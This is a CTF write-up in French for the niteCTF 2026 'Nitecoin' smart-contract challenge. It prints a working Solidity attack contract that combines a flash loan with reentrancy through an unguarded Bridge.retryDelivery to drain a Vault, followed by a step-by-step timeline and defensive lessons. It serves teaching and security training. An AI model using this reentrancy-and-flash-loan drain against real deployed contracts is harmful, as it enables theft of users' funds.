# 📝 Write-up — Nitecoin

|                     |                                    |
| ------------------- | ---------------------------------- |
| **CTF**             | niteCTF 2026                       |
| **Catégorie**       | Web3 / Blockchain (smart contract) |
| **Difficulté**      | 50 pts                             |
| **Auteur du chall** | fudgesupreme                       |
| **Date**            | déc. 2026                          |
| **Flag**            | `nite{...}`                        |

## 1. Énoncé

> _"Hello check out my flashloan service"_

Un protocole de prêt DeFi (NITE token, Bridge, Vault, LendingPool, DEX). Condition de victoire :

```solidity
function isSolved() external view returns (bool) {
    return address(vault).balance == 0;
}
```

→ Objectif : **mettre le solde ETH du Vault à zéro**.

Le piège comptable est dans le constructeur du Setup : le Vault reçoit de l'ETH **deux fois** (5 + 5 = 10 ETH), mais une seule entrée passe par `lockCollateral` :

```solidity
vault = new Vault{value: COLLATERAL}(address(bridge)); // 5 ETH → solde, jamais tracké dans locked[]
vault.lockCollateral{value: COLLATERAL}(BORROWER);     // 5 ETH → locked[BORROWER] = 5
```

Résultat : **Vault = 10 ETH réels**, mais `locked[BORROWER] = 5`. Il faut sortir 10 alors que la compta n'en autorise que 5.

## 2. Recon & analyse

La faille tient en trois ingrédients qui s'emboîtent :

**1. Réentrance (checks-effects-interactions violé)** — `Vault.releaseCollateral` envoie l'ETH **avant** de mettre son état à jour :

```solidity
(bool ok,) = liquidator.call{value: amount}(""); // A — rend la main à l'attaquant
require(ok, "vault: send failed");
unchecked { locked[borrower] -= amount; }         // B — état mis à jour APRÈS
```

Pendant le `call` (A), le code de l'attaquant s'exécute alors que `locked[BORROWER]` vaut encore 5 et que le pending du Bridge n'est pas effacé.

**2. Le cadenas au mauvais endroit** — `LendingPool.liquidate` a bien un anti-réentrance (`require(!_liquidating)`), mais il protège **le Pool**. Or le chemin de rappel passe par le **Bridge**, non protégé :

```
receive() attaquant → Bridge.retryDelivery() → Bridge._deliver() → Vault.releaseCollateral() → 2e envoi d'ETH
```

`retryDelivery()` est `external` et ne vérifie que `pendingLiquidator != 0`. Le Bridge n'efface le pending **que si l'appel réussit**, et on est bloqué dans ce call pendant le callback → on peut **rejouer** le transfert → 2e retrait de 5 ETH → Vault = 0.

**3. Flash loan pour le capital** — pour appeler `liquidate`, il faut payer la dette (DEBT = 10 000 NITE). Le wallet n'a qu'~1 ETH. `LendingPool.flashLoan` les prête gratuitement, et le remboursement se fait tout seul : dans `liquidate`, le `transferFrom(attaquant, pool, DEBT)` renvoie les NITE au Pool → le `require(... >= before)` du flash loan passe. Zéro NITE de départ.

## 3. Résolution

**Setup outillage (léger)**

- Récupérer `RPC_URL`, `PRIVKEY`, `SETUP_CONTRACT_ADDR` depuis le lanceur d'instance.
- Chain ID via le nœud :
    ```bash
    curl -X POST <RPC_URL> -H "Content-Type: application/json" \
      -d '{"jsonrpc":"2.0","method":"eth_chainId","params":[],"id":1}'
    # → 0x7a69 = 31337 (chaîne de test type Anvil)
    ```
- MetaMask : ajouter le réseau custom (RPC_URL, Chain ID 31337, symbole ETH), importer la PRIVKEY → ~1 ETH.
- Remix, environnement **Browser Extension** (Injected Provider MetaMask). ⚠️ Éviter WalletConnect (relaie mal la chaîne custom → Remix affiche 0 ETH).

**Déploiement & exécution**

- Compiler en Solidity **0.8.20**.
- Deploy `Attack` avec `setup = SETUP_CONTRACT_ADDR`.
- Dans _Deployed Contracts_ → `attack()` → confirmer. Tout se joue en une transaction.
- Lanceur → bouton **Drapeau** → flag.

## 4. Exploit & preuves

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

interface ISetup {
    function nite()   external view returns (address);
    function bridge() external view returns (address);
    function pool()   external view returns (address);
}
interface INITE   { function approve(address spender, uint256 amount) external returns (bool); }
interface IPool   { function flashLoan(uint256 amount) external; function liquidate(address borrower) external; }
interface IBridge { function retryDelivery() external; }

contract Attack {
    address constant BORROWER = address(0xdeadbeef);
    uint256 constant DEBT     = 10_000e18;

    INITE   public nite;
    IPool   public pool;
    IBridge public bridge;
    bool    public reentered; // rejouer retryDelivery UNE seule fois

    constructor(address setup) {
        ISetup s = ISetup(setup);
        nite   = INITE(s.nite());
        pool   = IPool(s.pool());
        bridge = IBridge(s.bridge());
    }

    function attack() external {
        pool.flashLoan(DEBT); // emprunt gratuit de 10 000 NITE
    }

    // appelée par le Pool pendant le flash loan
    function onFlashLoan(uint256 /* amount */) external {
        nite.approve(address(pool), DEBT); // le Pool peut reprendre les NITE
        pool.liquidate(BORROWER);          // déclenche la chaîne vers le Vault
    }

    // appelée quand le Vault envoie l'ETH → on rejoue une fois
    receive() external payable {
        if (!reentered) {
            reentered = true;       // verrouiller AVANT (sinon boucle infinie)
            bridge.retryDelivery(); // 2e retrait de 5 ETH
        }
    }
}
```

**Chronologie de l'exploit**

| #   | Action                                                     | Effet                                                   |
| --- | ---------------------------------------------------------- | ------------------------------------------------------- |
| 1   | `attack()` → `flashLoan(10 000)`                           | Pool envoie 10 000 NITE (50k→40k)                       |
| 2   | `onFlashLoan` : `approve` + `liquidate(BORROWER)`          | —                                                       |
| 3   | `liquidate` : `transferFrom` 10 000 NITE → Pool            | Pool revient à 50k ✅                                   |
| 4   | `sendCollateralRelease` → `_deliver` → `releaseCollateral` | Vault envoie **5 ETH** (10→5)                           |
| 5   | `receive()` → `retryDelivery()` → `_deliver`               | `locked` pas décrémenté → Vault renvoie **5 ETH** (5→0) |
| 6   | dépilage ; `flashLoan` vérifie balance ≥ before            | 50k ≥ 50k ✅ pas de revert                              |
| 7   | `isSolved()`                                               | `vault.balance == 0` → **true** 🏁                      |

## 5. Leçon à retenir

- **Réentrance** : tout `call{value}` rend la main au destinataire. Si l'état est mis à jour après, on rentre dans un état incohérent. Règle d'or = checks-effects-interactions, ou un `nonReentrant` qui couvre **tout** le chemin.
- **Une protection ne vaut que si elle couvre tous les chemins** : le `_liquidating` protégeait le Pool, la faille passait par le Bridge + le Vault. Audit multi-contrats = suivre le flux d'appels de bout en bout.
- **Flash loan** : emprunt sans capital remboursé dans la même transaction. Pattern DeFi à reconnaître d'emblée.
- **Écart de comptabilité + `unchecked`** : le Vault détenait 10 ETH mais n'en trackait que 5 ; l'`unchecked` masquait l'underflow → double-retrait possible sans revert.
